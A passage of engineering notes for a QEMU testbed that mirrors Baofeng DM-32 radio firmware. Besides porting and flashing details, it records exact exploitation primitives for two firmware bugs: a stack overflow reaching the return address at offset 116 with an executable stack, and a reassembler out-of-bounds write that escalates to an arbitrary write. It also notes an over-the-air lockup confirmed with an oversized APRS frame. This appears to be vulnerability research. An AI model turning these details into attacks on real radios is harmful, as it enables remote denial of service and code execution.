     number driving the offset. The counter stayed 0x0c (one block) instead of marching to 810.
  c. **Block stride / loss:** real rate-1/2 blocks extract as 12 B here; the counter field sits at offset
     810 (= block 81 x 10 B in the stock) - stride and the ~46% deframe rate both need settling to land the
     write on the counter in a single packet.
These are DMR confirmed-data protocol-layer items (header, DBSN sequencing, block stride), separate from
the reassembler OOB primitive itself (which is 1:1 and proven in QEMU / via the host-inject shim).

<a id="doc-qemu-1to1-fidelity-audit-md--infrastructure-proven-this-session"></a>
#### Infrastructure proven this session
- **At-will reflash both ways, no user:** `flash_self.py` (via the testbed's own dbglink) and
  `stubtool.py --rfoundry-enter` (via a running RadioFoundry). Flip testbed<->RadioFoundry freely.
- RadioFoundry `classic-rxmon` (`open25/.../build/classic-rxmon/rfoundry_dm32.bin`) is the reference
  receiver + register oracle (`rfoundry_debug.py peek`, `view --section dmr_data_stats`, `radio mode dmr`).


---

<a id="doc-qemu-1to1-flashing-md"></a>
## QEMU_1to1/FLASHING.md

<a id="doc-qemu-1to1-flashing-md--flashing-the-µcos-port-onto-a-real-dm-32--open25-radio"></a>
### Flashing the µC/OS port onto a real DM-32 / Open25 radio

> **Correction:** an earlier draft of this file wrongly said "there is no DM-32/Open25 flasher in this
> project." That was wrong. The flasher exists and has been used many times:
> - **Bootloader jump over serial:** `rfoundry_debug.py reboot --rom-dfu` (or `radio_ctl.py reboot`) resets
>   the running firmware into the Baofeng bootloader / DFU over the debuglink serial.
> - **Flash tool:** `open25/build/upstream/tools/dm32_migrate.py flash --image <img>` — writes the image
>   **through the Baofeng bootloader** (`cps.write_image`), leaving the bootloader at `0x03000000–0x0300BFFF`
>   intact (= the recovery path). The browser **Flasher v3** (kd8zmm.com/open25-dm32) is the GUI equivalent.

<a id="doc-qemu-1to1-flashing-md--the-one-real-blocker-image-formatlayout"></a>
#### The one real blocker: image format/layout
The serial flasher writes the **RadioFoundry image format** (`rfoundry_dm32_codec.bin` — the app **raw from
XIP base `0x0300c000`**, with the AMBE codec merged), into the app region via the Baofeng bootloader. It does
**not** write the bootloader region, so it cannot take a full-flash stock-layout image.

Our port is currently built **stock-layout** (header `0x03000000`, app `0x03001000`). To flash it through the
established serial route it must be **repackaged to the RadioFoundry app layout**:
1. **Relink** the port to FLASH base `0x0300c000` (the Open25 app base) with the RadioFoundry app entry
   format (matching `open25/build/upstream` board `dm32`'s linker/entry — no DH_FLAG header; the bootloader
   jumps to the app's entry).
2. Produce the raw `.bin` from `0x0300c000`.
3. Flash: `dm32_migrate.py flash --image ucos_port_rfoundry.bin [--stock-image]` (`--stock-image` skips the
   codec check; our data-bug port needs no vocoder). The pinned **RAM** structures (`0x3a270`, `0x3bfd4`,
   `0x3e174`, `0x3ed78`, baseband `0x16000000`) are RAM and are unaffected by the flash base change.

(A full-flash replacement at SPI `0x0` — our current stock-layout image — is only possible with an external
SPI programmer, not the serial bootloader route, and would overwrite the recovery bootloader. Not recommended
given the serial route exists.)

<a id="doc-qemu-1to1-flashing-md--boot-test-once-flashed"></a>
#### Boot test once flashed
Build the port `HW=1 DBGLINK=1` (PLL init + UART + GPIO, waits for serial, no auto-crash), repackaged per
above. After flashing + power-on:
`python3 ucos3_playground/host/dbglink.py --dev <port> --baud 115200 ping` → **`UCOS-DBG1`** = it booted and
runs on the radio. (Note: the dbglink protocol here is the simple A5 5A framing; the RadioFoundry debuglink
uses CRC16 framing — see `playground/host/itl.py` — so the port's own `dbglink.py` is the matching client.)

<a id="doc-qemu-1to1-flashing-md--risks-lower-than-a-full-flash-but-real"></a>
#### Risks (lower than a full-flash, but real)
- Recoverable: the Baofeng bootloader is left intact; a bad app re-flashes via the same route (or restore the
  original `GD25080ETIG.BIN` / `dm32uv_restore_point_2026-11-26.bin`).
- GPIO power-hold polarity is RE-grounded but not scope-verified; clock init is captured live but not scoped.

<a id="doc-qemu-1to1-flashing-md--status-relink-done--boot-verified"></a>
#### Status: relink DONE + boot-verified
- **Relinked** to the RadioFoundry app layout: `bsp/dm32_rfoundry.ld` (FLASH origin `0x0300C000`, no DH_FLAG
  header, `_start` first; RAM capped below the codec window; the stock-pinned RAM structs unchanged). Build
  with `make RFOUNDRY=1 HW=1 DBGLINK=1`. Output: **`ucos_port_rfoundry.bin`** (22,784 B).
- **Boot-verified in QEMU** via the Baofeng-bootloader-style entry (loaded at `0x0300C000`, PC set there):
  `dbglink ping` → **`UCOS-DBG1`**, `peek 0x3a270` → **`FLAG`**. So it boots and runs from `0x0300C000`.

<a id="doc-qemu-1to1-flashing-md--flashing-it-rfoundry-cli-radio-on-devcuusbserial-83120"></a>
#### Flashing it (rfoundry CLI; radio on `/dev/cu.usbserial-83120`)
The CLI is `python3 -m rfoundry` (run from `open25/build/upstream/tools/rfoundry`). The flash command wants
the image **plus a `.json` manifest** (`rfoundry-release/1`: board `dm32`, image size/sha256,
`ranges=[{addr 0x0300C000, size 22784}]`, the dm32 `sectors`, and `codec {included:false, …, keep_supported}`).
The dm32 sector map + codec profile are in `rfoundry/boards.py`; `--codec keep` leaves the radio's codec
untouched (our data-bug port needs no vocoder — "FM only" is fine). **Always `--dry-run` first** (prints the
sectors it would erase/write, touches nothing; `verify()` refuses an unsafe manifest):

```
python3 -m rfoundry flash ucos_port_rfoundry.bin --board dm32 --route auto --codec keep \
    --stock <GD25080ETIG.BIN> --port /dev/cu.usbserial-83120 --dry-run
```

Then drop `--dry-run` (add `-y`) for the real write. Recovery stays intact (Baofeng bootloader untouched;
re-flash RadioFoundry or the stock dump). Image sha256: `d8cbb94256bc787c514bea444cf20d1dacce02d746de847b08a549e3934167b0`.


---

<a id="doc-qemu-1to1-port-notes-md"></a>
## QEMU_1to1/PORT_NOTES.md

<a id="doc-qemu-1to1-port-notes-md--µcos-iii-ck803s-c-sky-playground--port-notes"></a>
### µC/OS-III CK803S (C-SKY) playground — port notes

Goal: a µC/OS-III base on CK803S in `qemu-system-cskyv2 -M virt -cpu ck803`, as an RTOS-accurate playground
for APRS / DMR-reassembly / stack-overflow / code-exec experiments matching the stock Baofeng DM-32
(DM32.01.01.032, DP570UV). Models the stock's RTOS behavior (task-stack geometry, OS_TCB layout, context switch) — NOT the stock's exact
app addresses. NOTE (allocator): the **stock uses a CUSTOM heap** (block magics "POOL" 0x4c4f4f50 / "HEAP"
0x50414548; validate @0x0306afcc, stamp @0x0306acb0), **NOT uC-LIB `Mem_Pool`** — so BadAlloc (CVE-2021-26706)
does NOT apply to the stock. uC-LIB `lib_mem.c` (BadAlloc) is in these cloned sources as a *representative*
allocator; to mirror STOCK allocation exactly, model the custom POOL/HEAP-magic heap instead.

<a id="doc-qemu-1to1-port-notes-md--sources-apache-20-cloned-to-vendor"></a>
#### Sources (Apache-2.0, cloned to `vendor/`)
- `vendor/uC-OS3`   (github.com/weston-embedded/uC-OS3)  — kernel + Ports (no C-SKY port → we write one)
- `vendor/uC-CPU`   — CPU abstraction (need a C-SKY `cpu.h` + `cpu_a.S`: IRQ dis/en, CntLeadZeros)
- `vendor/uC-LIB`   — `lib_mem.c` (the BadAlloc allocator), `lib_def.h`, str/math

<a id="doc-qemu-1to1-port-notes-md--c-sky-ck803s-context-switch--reversed-from-the-stock-radio-the-reference-port"></a>
#### C-SKY (CK803S) context switch — REVERSED FROM THE STOCK RADIO (the reference port)
Stock restore epilogue @0x03002290 / @0x030022fa (firmware_analysis/GD25Q80_xip_0x03000000.dis):
```
mtcr r0, cr<4,0>        ; EPC  = PC     (return address)
mtcr r0, cr<2,0>        ; EPSR = PSR    (saved status)
ld.w r15, (r14, 0x38)   ; restore r15 (lr)
ldm  r0-r13, (r14)      ; restore r0..r13
addi r14, r14, 68       ; pop 68-byte (0x44) frame
rte                     ; PC<-EPC, PSR<-EPSR, re-enable per PSR
```
Control regs on this CK803S: **cr0=PSR, cr1=VBR, cr2=EPSR, cr4=EPC** (stock save reads mfcr cr2/cr4).

<a id="doc-qemu-1to1-port-notes-md--task-context-frame-68-bytes--0x44-lowhigh-address-stack-grows-down-spr14"></a>
##### Task context frame (68 bytes / 0x44), low→high address (stack grows DOWN; SP=r14):
| offset | contents |
|---|---|
| 0x00..0x37 | r0, r1, …, r13 (14 regs) |
| 0x38 | r15 (lr) |
| 0x3C | PSR  (EPSR) |
| 0x40 | PC   (EPC) |

`OSTaskStkInit` builds this with: PC = task entry, PSR = initial (interrupts enabled, e.g. mfcr PSR | EE|IE),
r0 = task arg (p_arg), r15 = a task-exit trap, rest = debug fill.

<a id="doc-qemu-1to1-port-notes-md--port-files-to-write-srcport"></a>
##### Port files to write (`src/port/`)
- `os_cpu.h`     — OS_TASK_SW() (trap), OS_CPU_SR type, macros.
- `os_cpu_c.c`   — OSTaskStkInit (build the 68B frame above), OSInitHookBegin, OSTaskSwHook (empty), OSTimeTickHook.
- `os_cpu_a.S`   — OSStartHighRdy (load first task SP, restore frame, rte), OSCtxSw (trap #0), the trap/
                   exception handler that does the save → swap OSTCBCurPtr=OSTCBHighRdyPtr → restore → rte.
- `cpu.h`/`cpu_a.S` (uC-CPU) — CPU_SR_Save/Restore = psrclr/psrset `ie` (or mfcr/mtcr PSR), CPU_CntLeadZeros = `ff1`.

<a id="doc-qemu-1to1-port-notes-md--bsp-bsp-for-qemu-system-cskyv2--m-virt--cpu-ck803"></a>
#### BSP (`bsp/`) for qemu-system-cskyv2 -M virt -cpu ck803
- startup: set VBR → vector table; set SP; zero .bss; copy .data; call main.
- tick: CK803S CORET (SysTick-like) or the virt board timer → OS tick ISR → OSTimeTick + OSIntExit.
- UART: the virt board 16550-style UART for printf (DM32 UART base differs; use the virt UART for the playground).
- vectors: reset, the exception for trap #0 (OSCtxSw), the timer IRQ.

<a id="doc-qemu-1to1-port-notes-md--milestone-1a--bare-metal-bring-up-works-2026-11-29-"></a>
#### Milestone 1a — BARE-METAL BRING-UP WORKS (2026-11-29) ✓
UART output confirmed on `qemu-system-cskyv2 -M dm32 -cpu ck803`. The working recipe + gotchas:
- **Boot from FLASH, not IRAM.** The dm32 board forces PC from the flash header (ignores ELF entry). Build a
  flash image (`objcopy -O binary` → `app.bin`, `-kernel app.bin`), NOT an IRAM ELF. Required header at
  flash 0x03000000: word@0x00 **DH_FLAG = 0x0c646874**, word@0x04 **entry = 0x03001000** (→ _start),
  word@0x08 = 0x0f647874; real code at **flash+0x1000 (0x03001000)**. PC = *(flash+0x04).
- **QEMU args:** `-display none -monitor none -serial stdio` (NOT `-nographic` + `-serial stdio` — they both grab stdio).
- **UART0 @0x14030000 = serial_hd(0).** `csky_uart` is in FIFO mode → **poll TEMT (LSR bit 0x40), NOT THRE (0x20)**
  (THRE polarity is inverted in FIFO mode; it reads clear=ready, so a THRE-set wait hangs forever). LSR @ +0x14, THR @ +0x00.
- **Linker:** `.text`/`.rodata` XIP in flash @0x03001000; `.data` VMA in IRAM (0x10000) with LMA in flash (`AT(_etext)`);
  `.bss` + stack in IRAM. **Startup** (`bsp/startup.S`): copy .data (LMA→VMA), zero .bss, set SP=_estack, `jbsr main`.
- Files: `bsp/startup.S`, `src/main.c`, `bsp/dm32.ld`, `Makefile` (`make run`). Build: csky-elf-gcc `-mcpu=ck803`.

<a id="doc-qemu-1to1-port-notes-md--milestone-2--multitasking--context-switch-work-2026-11-29-"></a>
#### Milestone 2 — MULTITASKING + CONTEXT SWITCH WORK (2026-11-29) ✓
`make run` boots µC/OS-III on CK803S and runs a 2-task semaphore ping-pong to completion. Every
A<->B handoff is a full task-level context switch (`OSSched -> OSCtxSw -> trap 0 ->
OS_CPU_TrapHandler`), restoring the reversed 68-byte frame. Validated: OSStartHighRdy, OSTaskStkInit
(the stock frame), OSCtxSw/trap save+restore of BOTH fresh and trap-saved frames, the uC-CPU C-SKY
critical-section layer. Vector numbers (from QEMU target/csky + hw/csky/dm32.c):
- NOTE (historical; SUPERSEDED): OSCtxSw was first built on `trap 0` (= exception vector 16,
  EXCP_CSKY_TRAP0, a 4-byte instr). It is now a plain function matching the stock (no trap) -- see the
  "OSCtxSw is a FUNCTION" correction in the END-TO-END AUDIT. The EPC/+4 gotcha below applied only to
  that old trap-based version and no longer exists.
- **`trap 0` = exception vector 16** (EXCP_CSKY_TRAP0). `trap 0` is a **4-byte** instruction.
- **Timer tick = CPU vector 33**: DW APB timer ch0 -> PIC source 1; CPU vector = PIC source + 32.
- CPU fetches the handler ADDRESS from `*(VBR + idx*4)`; VBR set in startup.S (cr1). rte uses EPC(cr4)/EPSR(cr2).
- **GOTCHA (cost a hang):** on `trap`, QEMU sets `EPC = address of the trap instruction itself`
  (csky_cpu_do_interrupt: `epc = env->pc`), so a trap-saved frame re-executes `trap 0` on restore
  unless the handler advances the saved PC by +4. The **tick ISR must NOT** advance EPC (a hardware
  IRQ re-executes the interrupted instruction). The fresh-frame path (OSTaskStkInit) is unaffected,
  which is why the FIRST switch worked and only the second (restoring a trap-saved frame) hung.
- **Build gotcha:** uC/OS-III's `OS_EXT` globals are tentative definitions; GCC 10+ `-fno-common`
  rejects them -> build with **`-fcommon`**.

<a id="doc-qemu-1to1-port-notes-md--status"></a>
#### Status
- [x] sources cloned; lib_mem (BadAlloc) present; ARMv7-M port reviewed (Cortex-M-specific, structural guide only)
- [x] **bare-metal bring-up WORKS** (flash boot + startup + UART, recipe above)
- [x] **C-SKY context frame + control-reg map reversed from stock** (above)
- [x] **port asm/c + uC-CPU C-SKY + configs written** (`src/port/`, `src/*cfg*.h`)
- [x] **BSP (startup/vectors/UART + timer/PIC helpers)** for qemu -M dm32 (`bsp/`)
- [x] **build (csky-elf-gcc) -> boots 2 tasks + context switch in QEMU** (milestone 2 above)
- [x] **preemptive tick WORKS via the stock's COMMON DISPATCHER** (timer ch0 -> PIC src1 -> vec33 ->
      OS_CPU_IntDispatch -> OS_CPU_ISR_Table[1]=BSP_TickHandler -> OSTimeTick; OSIntExit -> OSIntCtxSw);
      OSTimeDly(100) returns every 100 OSTickCtr increments. **PIC needs an explicit EOI** (write
      PIC_COW1@0x10 bit2, done in the dispatcher) in addition to the timer EOI; `rte` does NOT end PIC service.
- [x] **ISR model matched 1:1** (dedicated ISR stack + common dispatcher + sw vector table + scratch SP);
      see the STACK/ISR section (incl. the r15-clobber fix that first hung it).
- [x] **stock allocator reversed + modeled 1:1** (`src/heap/pool_heap.*`). It is a SEGMENT-BASED
      **BUMP (sbrk) allocator** (Micrium uC/LIB `Mem_Seg` design), NOT a free-list/`Mem_Pool` heap.
      Reversed stock routines: stamp/init @0x0306acac, bump-alloc core @0x0306ac5c, rem-size/validate
      @0x0306af84, seg-clear @0x0306b048. Magics tag the SEGMENT DESCRIPTOR (@PCB 0x45200): POOL
      0x4c4f4f50, HEAP 0x50414548, NONE 0x454e4f4e (cleared). Descriptor offsets (compile-time-asserted
      in the model): magic@0, selfptr@4, base@0x38, cur@0x3c, size@0x40, free@0x44.
      Alloc = align `cur` up, `cur+=need`, `free-=need`, return aligned ptr. NO inline block header, NO
      free list, NO coalescing, NO per-block free (the only "free" clears the whole segment -> NONE).
      Self-test confirms allocations are physically contiguous (b-a == payload size, no header gaps).
- [ ] add overflow/reassembler test cases + oracle; then layer Open25 APRS/DMR/debuglink

<a id="doc-qemu-1to1-port-notes-md--power-hold-gpio--dynamic-trace-2026-11-30-partial"></a>
#### Power-hold GPIO — dynamic trace (2026-11-30, partial)
Booted the STOCK firmware on `-M dm32` (boots natively: DH_FLAG header 0x0c646874, entry 0x03001000) and
watched the GPIO DR(+0)/DDR(+4) regs over the gdb stub. Boot GPIO-init is clean code @0x3001600 using a
pin abstraction (pins 0-95 = bank A 0-31 / B 32-63 / C 64-95; helpers: 0x3001124 set-output(pin,val),
0x300121c config(pin,..), 0x11d38). Findings: FIRST GPIO outputs = pins 32,33 (bank B bits 0,1) driven
LOW; boot-mode INPUT pins = 43,51 (B bits 11,19, read by the boot ROM @0x030017d0 for normal-vs-recovery);
bank C bits 7-14 driven high (a bus); bank A bit 18 toggles repeatedly (a bit-banged clock). The FD6818 is
the RF TRANSCEIVER (not the PMIC). So the power-hold is most likely bank B bit 0/1 (active-low, held low to
keep power), but CONFIRMING the exact bit needs triggering a real shutdown (to see it released) -- left as a
follow-up. Enough for the point: power-off is firmware-driven (a held GPIO), so a hung CPU can't release it.

<a id="doc-qemu-1to1-port-notes-md--why-the-radio-locks-up--cant-power-off--the-rtostask-mechanism-2026-11-30"></a>
#### WHY THE RADIO LOCKS UP / CAN'T POWER OFF — the RTOS/task mechanism (2026-11-30)
The observable DoS symptoms (hard lock; power dial won't turn it off) are RTOS-task effects of the
corruption. This is WHY the testbed models the task machinery. Grounded chain:
- **RTOS + tasks (confirmed via strings in GD25080ETIG.BIN):** uC/OS-III (strings "uC/OS-III Idle/Tick/
  Stat/Timer Task") with tasks `cds` (DMR data/parser -- where bug#1/#2 execute), `ShutDown` + `InputAlter`
  (power-switch / key handling), `TmrHnd`, menu, rf, gps, sound, usb, + the system tasks.
- **Corruption -> RTOS death (two paths):**
  - bug#1 (stack smash): corrupts the cds task's saved r15 -> on return PC jumps to garbage -> CK803 fault
    (VBR @0x10000; vector table source @flash 0x3001f48, vector[0]=0x03001000=reset).
  - **The fault handlers are naked `br .` INFINITE SPIN LOOPS** (CONFIRMED): vector[2] access-error ->
    0x03001080 `br 0x3001080`, vector[4] illegal -> 0x03001086 `br .`, etc. (almost every fault vector is its
    own 2-byte spin at 0x0300107e..0x03001090). Faults enter with IE cleared by hardware, so the spin runs
    with INTERRUPTS DISABLED -> no tick, no scheduler, no task ever runs again. There is no fault recovery,
    no reset, no logging. THIS is the hard lock: one corrupted return/pointer -> fault -> spin-forever-IE-off.
    (The testbed reproduces this exactly: its `_cpu_default_handler` is the same `br .` spin, and vectors
    1..31 point at it, so a corrupted return/SP in the testbed faults into an identical dead spin.)
  - bug#2 (arbitrary write): can overwrite ANY task's OS_TCB. **StkPtr is at TCB+0, and OSCtxSw loads
    `SP = *(TCB+0)` with NO validation** (stock @0x3002270: `ld.w r14,(OSTCBHighRdyPtr,0)`). So corrupting a
    TCB's StkPtr -> the next switch to that task loads a garbage SP -> restores a garbage frame -> fault.
    Same for OSTCBCurPtr / OSRdyList / OSPrioTbl -> the scheduler jumps to garbage.
- **No watchdog recovery:** the firmware does NOT actively use the HW watchdog (@0x14010000; only 1
  ambiguous ref), so a fault-spin / scheduler-death is PERMANENT -> the radio stays frozen (matches the
  "dead, power-cycled" observation; it does not auto-reboot).
- **Scheduler global cluster (bug#2 corruption targets), mapped:** the core scheduler pointers live in a
  ~40-byte bss window: **OSTCBCurPtr @0x16e30** (22 refs), **OSTCBHighRdyPtr @0x16e38** (10 refs), with
  more scheduler state at 0x16e28..0x16e4c (a heavily-referenced global @0x16e44, ready-list/prio class).
  An arbitrary write (bug#2) anywhere in this window corrupts the current/highest TCB pointers -> the next
  OSCtxSw loads SP from a garbage TCB (`ld.w r14,(TCB,0)`, no validation) -> fault -> the `br .` spin.
  This is the direct corruption->scheduler-death->lockup path, and the testbed has the same cluster
  (OSTCBCurPtr/OSTCBHighRdyPtr/OSPrio*), so it is reproducible.
- **Power dial can't turn it off:** power-off is SOFTWARE-mediated -- the ShutDown/InputAlter task reads the
  dial's power switch (ADC power-sense on the board) and does the clean shutdown (releasing the power-hold
  GPIO). A frozen RTOS -> that task never runs -> the power latch stays asserted -> the dial does nothing ->
  manual power-cycle. (A hardware-only switch would cut power regardless; the observed "can't power off" is
  itself the evidence the MCU must act.) STATIC-RE LIMIT: the exact power-hold GPIO byte is in the task/UI
  descriptor-table region (0x3071e00+) which disassembles as data tables, not clean code, so the specific
  GPIO address is not pinned statically; the software-power-off conclusion rests on the fault-spin + absent
  WDT + the symptom itself, not on that byte. Pinning the GPIO would need dynamic tracing.
- **Testbed relevance:** the testbed reproduces this exact machinery -- OS_TCB with StkPtr@0, task stacks,
  OSCtxSw loading `*(TCB+0)` unvalidated, the scheduler -- so an arbitrary-write PoC here can demonstrate the
  corruption -> scheduler-death chain safely (e.g. overwrite a dummy TCB's StkPtr -> the next switch faults),
  reproducing the lockup mechanism in a controlled environment.

<a id="doc-qemu-1to1-port-notes-md--bug1-rf-trigger-path--traced-2026-11-30"></a>
#### bug#1 RF TRIGGER PATH — traced (2026-11-30)
How a received frame reaches the overflow (so the testbed PoC can drive it the same way):
- RX DMR short-data -> cds task staging STRUCT @0x3ed78: `u16 len @+0`, data buffer @0x3ed7a (+2).
- The sole caller of addAprsRecord is @0x3062e88. Its setup: `lrw r0,0x3ed7a` (src = staging data),
  `subi r3,r0,2`=0x3ed78, `ld.h r1,(r3)` (len = the staged u16), `bsr addAprsRecord`.
- The ONLY gate at the call site: `if ([0x3e08c+0x11] & 4) skip` (0x3062e7e bnez -> epilogue); otherwise
  addAprsRecord runs. There is NO length clamp between the staged `len` and the memcpy.
- So the staged record length (u16 @0x3ed78) flows straight to the memcpy size; a staged APRS record
  longer than ~116 bytes overflows addAprsRecord's stack frame.
- HONEST OTA status (per [[dm32-stock-aprs-overflow]]): a bladeRF 149B oversized-APRS frame (ch8, APRS-RX
  bit MANUALLY enabled) HARD-LOCKED the stock radio = an OTA DoS confirmed 2026-11-29. BUT an earlier
  "lockup" was retracted as a PSEARCH-serial artifact, and a zero-serial test saw the frame received-but-
  NOT-stored. So: the OTA hard-lock is real, but attributing it SPECIFICALLY to addAprsRecord's overflow
  (vs another effect of the oversized frame) and the exact received->0x3ed78 staging chain are NOT fully
  nailed, and whether the APRS-RX bit is REQUIRED is untested. The overflow is a real static defect with a
  clamp-free call path; full OTA attribution is the open item.

<a id="doc-qemu-1to1-port-notes-md--bug1-addaprsrecord-overflow-geometry--confirmed-from-the-binary-2026-11-30"></a>
#### bug#1 (addAprsRecord) OVERFLOW GEOMETRY — confirmed from the binary (2026-11-30)
Exact mechanics the testbed PoC must reproduce (all verified in the stock image):
- Frame: `push r4-r11,r15` (36B, saved r15 at the top = sp+132) then `subi sp,100` (100B locals).
- The vulnerable copy @0x030620bc: `addi r4,r14,16` (dest buffer = sp+16), `ld.w r2,(r14,0xc)` (len =
  the saved u16 record length, attacker-controlled 0-65535), `bsr 0x2b338` = memcpy(dest, src, len).
- **Buffer -> saved r15 = (sp+132) - (sp+16) = 116 bytes.** So len >= 120 overwrites the return address;
  bytes 120+ land on the (executable) stack as shellcode.
- The copy primitive @0x2b338 is a PLAIN BYTE memcpy: `ldr.b/str.b` loop of exactly `len` bytes, no
  null-stop and no bound check (`blsz r2` only skips len==0). So the payload is unrestricted (nulls OK).
- Combined with the 3 pillars below (overflow reaches r15, no canary, exec stack), bug#1 is a fully
  unmitigated stack overflow: control PC at offset 116, shellcode inline. The testbed reproduces every
  enabling condition (same frame convention, no canary, exec stack, a byte memcpy for the victim).

<a id="doc-qemu-1to1-port-notes-md--bug2-dmr-frame-reassembler-0x03024fd8-write-what-where--confirmed-from-the-binary-2026-11-30"></a>
#### bug#2 (DMR frame reassembler @0x03024fd8) WRITE-WHAT-WHERE — confirmed from the binary (2026-11-30)
Reassembly struct base = 0x3bfd4. Layout + mechanics (verified):
- **buffer @ struct+90 (0x5a)**; **offset counter @ +0x384 (u32)**; **max @ +0x38a (u16)** set by frame type
  (r0: 7->240/stride12, 8->511/stride18, 10->271/stride24); received bitmap @ +0x388; frag size @ +0x3b.
- Per fragment, the copy is the same byte memcpy @0x2b338 (no bound). Two OOB-write paths:
  - **Accumulation (0x3025064):** `memcpy(buffer + counter, frag, size); counter += size` (0x3025080) with
    the counter NEVER checked vs the buffer or the max -> enough fragments grow it unbounded -> OOB write.
  - **Direct offset (0x30250a6):** `offset = (received seq byte >> 1) * fragsize`, stored to the counter
    (0x30250ae), then `memcpy(buffer + offset, ...)` -> the attacker picks the write offset directly from
    the fragment's sequence byte (no check that seq < max fragments).
- **Counter self-hijack -> ARBITRARY WRITE:** buffer(+90) to counter(+0x384) is 0x32a = 810 bytes, so once
  the write offset reaches 810 the memcpy overwrites the counter field itself with attacker bytes; the
  counter then holds an attacker value and the next `buffer + counter` write lands anywhere -> write-what-
  where. The max @ +0x38a is used only for a bitmap XOR/validation at +0x388, NOT as a write bound.
- vs bug#1: bug#1 is a bounded stack smash (control PC at buffer+116); bug#2 is a heap/struct OOB that
  escalates to an arbitrary write -> can target code pointers, TCB StkPtr, the context frames, etc.
  Testbed reproduction: a struct {buffer@+90, counter@+0x384, max@+0x38a} + a reassemble fn that does
  `memcpy(buf+counter, frag, size); counter += size` (or counter = seq*size) with no cap -- byte memcpy,
  no bounds -- exactly the two paths above.

<a id="doc-qemu-1to1-port-notes-md--stack-exploitation-primitive-audit-2026-11-30--the-3-pillars-all-verified"></a>
#### STACK EXPLOITATION-PRIMITIVE AUDIT (2026-11-30) — the 3 pillars, all verified
What a stack overflow (bug#1 addAprsRecord / bug#2 reassembler) depends on, checked on the testbed:
1. **Frame convention matches the stock.** The stock addAprsRecord @0x03061fdc prologue is
   `push r4-r11, r15` (saves callee regs + LR ABOVE the locals) then `subi sp, 100` (locals below).
   Our csky-elf-gcc emits the identical convention (e.g. main: `push r4-r8,r15; subi sp,40`), so a local
   buffer overflow grows UP into the saved r15 (return address) -- the bug#1 primitive -- in the testbed too.
2. **No stack canary.** The stock prologue goes straight push->subi with no guard load/compare; our build
   has no __stack_chk symbols (-fno-stack-protector). So no canary to defeat, on either side.
3. **Executable stack (no NX) -- empirically confirmed.** CK803S is nommu (QEMU e804/nommu path; IRAM is
   plain RAM, no page-level execute protection). The AppExecProbe self-test writes a 2-insn CK803 stub
   (0x30AB `movi r0,0xAB`; 0x783C `rts`) into a STACK buffer, calls it, and gets 0xAB back -> stack-resident
   shellcode runs. (QEMU re-translates on write; real HW needs an I-cache flush -- noted in the probe.)
These three (overflow reaches saved r15, no canary, executable stack) are the whole stack-exploit model, and
all hold in the testbed -- so an overflow PoC built here is faithful to the stock.

<a id="doc-qemu-1to1-port-notes-md--end-to-end-memory-audit--verdict-2026-11-30-solid"></a>
#### END-TO-END MEMORY AUDIT — VERDICT (2026-11-30): SOLID
Full sweep of the memory handling; everything checks out and the full boot passes (heap self-test +
TCB layout + task-switch ping-pong + preemptive tick).
- **Memory map (no overlaps, big headroom).** IRAM 0x10000..0x58000. .bss 0x10000..0x12804 then a 16 KB
  boot stack to _estack=0x16808. Layout is sequential: TCB/stacks (A,B) -> AppArea heap [0x109d8,0x119d8)
  with its PCB at 0x119d8 (region_end==&PCB, as on the stock) -> scratch OS_CPU_IntSavedSP 0x11a20 ->
  dedicated ISR stack [0x11a28,0x11e28) -> OS_CPU_ISR_Table 0x11e28. Flash: header/.text/.vectors
  (.vectors 1024-aligned @0x03005400, 64 entries).
- **Context frame consistent across ALL paths.** OSStartHighRdy / OSCtxSw / OS_CPU_IntDispatch all use
  the identical 68-byte frame (r0-r13@0, r15@0x38, PSR@0x3c, PC@0x40). Resume-PC source differs by path
  exactly as on the stock: a VOLUNTARY switch (OSCtxSw) stores r15 (the caller's return) at 0x40; a
  PREEMPTED task (OS_CPU_IntDispatch) stores EPC there. Restore is shared.
- **OSCtxSw is a FUNCTION, not a trap** (CORRECTED 2026-11-30). The stock image contains NO `trap`
  instruction; its task switch @0x300225c is a bsr-called function that hand-builds the frame (r15 -> PC
  slot 0x40, EPSR -> 0x3c) and `rte`s. Our port originally used `trap 0` -> a trap handler (vector 16,
  EPC+4); that was a mechanism we introduced, not the stock's. Now OSCtxSw matches the stock: a function,
  no trap instruction, no trap vector used (vectors 1..31 all spin). Our build now also contains no `trap`
  opcode. (EPSR=cr2 is valid at OSCtxSw time because every restore does `mtcr cr2` and nothing clears it,
  so it holds the task's EE+IE PSR even inside OSSched's IE-disabled critical section.)
- **Allocator coherent.** 4 unsigned overflow guards + free check in bump order; CPU_CRITICAL_ENTER/EXIT
  on all runtime handlers; 8 compile-time offset asserts (magic@0,selfptr@4,next@0x08,prev@0x0c,base@0x38,
  cur@0x3c,size@0x40,free@0x44) — the build passing proves they hold. No per-block free; no fabricated primitive.
- **Mem_SegCreate modeled (hierarchical heap).** Pool_SegCreate carves a child's region OUT OF the parent's
  bump pointer (stock @0x306b094) and inits it as a POOL segment; children are carved sequentially so their
  regions are physically ADJACENT, and all descriptors sit on one doubly-linked list (links @+0x08/+0x0c).
  SegClr/destroy splices a descriptor out (the stock's one metadata unlink). A created descriptor carries
  the FULL stock field set (verified @0x306b238..0x306b424): base/cur/size/free @0x38-0x44 (the bump state)
  PLUS region-info addr@0x18, end@0x1c (=addr+size-1), size@0x28, name@0x34 (now in the struct, offsets
  compile-asserted). **addr/end/size are BOOKKEEPING** -- the allocator's bounds logic uses `free`@0x44, not
  `end`@0x1c (the +0x18/+0x1c reads near the allocator are stack locals, not descriptor reads), so corrupting
  `end` does NOT bypass an alloc bound; descriptor corruption that matters targets cur/free/magic (redirect
  next alloc) or next/prev (SegClr write-what-where). The POOL getter @0x306b444 exposes +0x24.
- **Interrupt masking bit-for-bit.** PSR bit6=IE (normal), bit4=FE (fast), bit8=EE. The stock critical mask
  (0x1018c) clears FE+IE; our CPU_SR_Save matches, and CPU_IntDis/En + OSStartHighRdy now clear/set BOTH
  FE+IE (were IE-only) so no fast-interrupt window is left open that the stock closes.

<a id="doc-qemu-1to1-port-notes-md--residual-known-uncertainties--not-modeled-honest-low-exploitation-weight"></a>
##### Residual known-uncertainties / not-modeled (honest, low exploitation weight)
- **Created-segment `selfptr`(+0x04) target.** The default HEAP seg's selfptr = self (verified from the stamp).
  For CREATED segments the +0x04 source is ambiguous from static RE (the carve reuses a stack local that at
  points holds the parent). Modeled as self (the functional choice; validate reads selfptr->base/cur/free and
  a POOL has its own bump state). Pinning it would need dynamic analysis.
- **Mem error codes.** The stock's public API returns 10000/10001/10101/10110/10120/10130-2/10201/10210/10211/
